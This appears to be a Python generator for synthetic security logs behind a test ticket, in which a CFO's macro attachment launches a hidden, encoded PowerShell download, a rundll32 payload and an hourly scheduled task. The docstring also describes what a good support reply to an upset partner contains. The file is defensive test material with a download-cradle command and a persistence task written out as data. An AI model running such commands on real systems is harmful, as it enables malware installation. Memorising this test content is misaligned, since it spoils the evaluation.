"""T-006: an upset partner asks why the CFO's laptop was isolated during year-end close.

Story (all invented):
  Northgate Freight Brokers is a 12-person brokerage in Atlanta, managed by
  the MSP Clearpath IT Solutions. On Wednesday 30 Dec 2026 at 2:46 p.m.
  Eastern, the CFO, Diane Prescott, opens Q4_Accruals_Final.xlsm from an
  Outlook attachment. Its macro starts a hidden, encoded PowerShell command
  that downloads upd.dll from a hosting-provider IP and runs it with
  rundll32. The DLL creates a scheduled task, \\OneDriveSyncHelper, that
  relaunches it every hour, and calls home. At 2:49 p.m. the SOC isolates
  the laptop and terminates the processes.

  The SOC report covers the macro and PowerShell. It doesn't mention the
  scheduled task, which the logs show still firing every hour overnight:
  each time, rundll32 tries to reach the same IP and isolation blocks it
  (event 5157). Releasing the laptop as it stands would let the DLL call
  home again. Diane's Microsoft 365 sign-ins show nothing unusual.

  The partner is angry: Diane couldn't finish the year-end accruals and
  nobody called first. They want the laptop back now. It's a real
  detection, so the isolation was right, but the impact is real too. A
  good reply acknowledges the impact without apologizing for the
  isolation, explains what was found in plain terms, says what must be
  removed before release and how release works (from the KB), offers a
  way for Diane to keep working meanwhile, and offers a call. The partner
  hasn't asked for a manager or threatened to leave, so this stays with
  SOC Support.
"""

from __future__ import annotations

import random
from datetime import timedelta

from partner_desk.synth import Org, User, _event_time, ip_info, noise_day, utc, windows_event, workdays

TICKET_ID = "T-006"
SOURCES = ("windows_security", "entra_signins")

WINDOW_START = utc(2026, 12, 28, 0, 0)
WINDOW_END = utc(2026, 12, 31, 13, 0)

# Facts the ticket refers to. Keep these in sync with data/tickets/T-006.json.
USER = "diane.prescott"
HOST = "NFB-LT-03"
ATTACHMENT = (r"C:\Users\diane.prescott\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook"
              r"\X7Q2M9K1\Q4_Accruals_Final.xlsm")
PAYLOAD = r"C:\Users\diane.prescott\AppData\Local\Temp\upd.dll"
PAYLOAD_IP = "203.0.113.60"
TASK_NAME = r"\OneDriveSyncHelper"
MACRO_OPENED = utc(2026, 12, 30, 19, 46, 12)     # 2:46 p.m. Eastern
TASK_CREATED = utc(2026, 12, 30, 19, 47, 52)
ISOLATED = utc(2026, 12, 30, 19, 49, 10)          # SOC action, recorded in the ticket

IP_INTEL = {
    "198.51.100.240": ip_info("Atlanta", "Georgia", "US", 65536, "Peachtree Business Fiber", ["business"],
                              "Northgate Freight Brokers office connection."),
    "198.51.100.241": ip_info("Atlanta", "Georgia", "US", 65537, "Magnolia Wireless", ["mobile"]),
    PAYLOAD_IP: ip_info("Prague", "Prague", "CZ", 65538, "Vltava Hosting", ["hosting"],
                        "Virtual server hosting provider. No prior connections from this client."),
}

OFFICE = r"C:\Program Files\Microsoft Office\root\Office16"
POWERSHELL = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
RUNDLL = r"C:\Windows\System32\rundll32.exe"


def build_org() -> Org:
    d = "northgatefreight.example.com"
    users = [
        User(f"walter.boyd@{d}", "Walter Boyd", "NFB-LT-01", "President"),
        User(f"karen.liu@{d}", "Karen Liu", "NFB-LT-02", "Controller"),
        User(f"{USER}@{d}", "Diane Prescott", HOST, "Chief financial officer"),
        User(f"marcus.tate@{d}", "Marcus Tate", "NFB-WS-04", "Freight broker"),
        User(f"jenna.solis@{d}", "Jenna Solis", "NFB-WS-05", "Freight broker"),
        User(f"andre.mitchell@{d}", "Andre Mitchell", "NFB-WS-06", "Freight broker"),
        User(f"chloe.barnes@{d}", "Chloe Barnes", "NFB-WS-07", "Carrier sales"),
        User(f"isaac.romero@{d}", "Isaac Romero", "NFB-WS-08", "Carrier sales"),
        User(f"tanya.fields@{d}", "Tanya Fields", "NFB-WS-09", "Accounts receivable"),
        User(f"greg.hollis@{d}", "Greg Hollis", "NFB-WS-10", "Accounts payable"),
        User(f"nadia.farouk@{d}", "Nadia Farouk", "NFB-WS-11", "Dispatcher"),
        User(f"sam.ortega@{d}", "Sam Ortega", "NFB-WS-12", "Office coordinator"),
    ]
    return Org(
        name="Northgate Freight Brokers",
        domain=d,
        tenant_id="2d9f6b83-a47e-4c1d-9e35-8f0a4b6c2d71",
        utc_offset_hours=-5,
        office_ip="198.51.100.240",
        mobile_ips=["198.51.100.241"],
        users=users,
        ip_intel=IP_INTEL,
    )


def _conn(when, app_path: str, event_id: int) -> dict:
    # 5156: the Windows Filtering Platform allowed a connection; 5157: it blocked one (here, because of isolation).
    return windows_event(when, event_id, HOST, {
        "Application": app_path.lower().replace("c:\\", "\\device\\harddiskvolume3\\"),
        "Direction": "Outbound", "DestAddress": PAYLOAD_IP, "DestPort": 443, "Protocol": 6})


def _cut_off_by_isolation(event: dict) -> bool:
    """Once isolated, the laptop logs nothing ordinary and Diane can't sign in from it."""
    if _event_time(event) <= ISOLATED:
        return False
    return event.get("Computer") == HOST or event.get("userPrincipalName", "").startswith(f"{USER}@")


def generate(rng: random.Random) -> dict[str, list[dict]]:
    org = build_org()
    logs: dict[str, list[dict]] = {s: [] for s in SOURCES}

    for day in workdays(WINDOW_START, WINDOW_END):
        noise = noise_day(rng, org, day, WINDOW_START, WINDOW_END)
        for source in SOURCES:
            logs[source].extend(e for e in noise[source] if not _cut_off_by_isolation(e))

    sec = logs["windows_security"]
    diane = {"SubjectUserName": USER, "SubjectDomainName": "AzureAD"}

    # --- The detection ----------------------------------------------------------
    sec.append(windows_event(MACRO_OPENED, 4688, HOST, {
        **diane, "NewProcessName": f"{OFFICE}\\EXCEL.EXE", "ParentProcessName": f"{OFFICE}\\OUTLOOK.EXE",
        "CommandLine": f'"EXCEL.EXE" "{ATTACHMENT}"'}))
    sec.append(windows_event(MACRO_OPENED + timedelta(seconds=39), 4688, HOST, {
        **diane, "NewProcessName": POWERSHELL, "ParentProcessName": f"{OFFICE}\\EXCEL.EXE",
        "CommandLine": ("powershell.exe -NoP -W Hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAu"
                        "AFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQARgBpAGwAZQAoAA==")}))
    sec.append(_conn(MACRO_OPENED + timedelta(seconds=51), POWERSHELL, 5156))
    sec.append(windows_event(MACRO_OPENED + timedelta(seconds=88), 4688, HOST, {
        **diane, "NewProcessName": RUNDLL, "ParentProcessName": POWERSHELL,
        "CommandLine": f"rundll32.exe {PAYLOAD},Start"}))
    sec.append(windows_event(TASK_CREATED, 4698, HOST, {
        **diane, "TaskName": TASK_NAME,
        "TaskContent": (f"<Task><Triggers><TimeTrigger><Repetition><Interval>PT1H</Interval></Repetition>"
                        f"</TimeTrigger></Triggers><Actions><Exec><Command>rundll32.exe</Command>"
                        f"<Arguments>{PAYLOAD},Start</Arguments></Exec></Actions></Task>")}))
    sec.append(_conn(TASK_CREATED + timedelta(seconds=13), RUNDLL, 5156))

    # --- After isolation: the task keeps relaunching the DLL every hour; isolation blocks each call home.
    when = TASK_CREATED + timedelta(hours=1)
    while when < WINDOW_END:
        sec.append(windows_event(when, 4688, HOST, {
            "SubjectUserName": USER, "SubjectDomainName": "AzureAD", "NewProcessName": RUNDLL,
            "ParentProcessName": r"C:\Windows\System32\svchost.exe", "CommandLine": f"rundll32.exe {PAYLOAD},Start"}))
        sec.append(_conn(when + timedelta(seconds=rng.randint(2, 6)), RUNDLL, 5157))
        when += timedelta(hours=1)

    for source in SOURCES:
        logs[source] = [e for e in logs[source] if WINDOW_START <= _event_time(e) < WINDOW_END]
    return logs
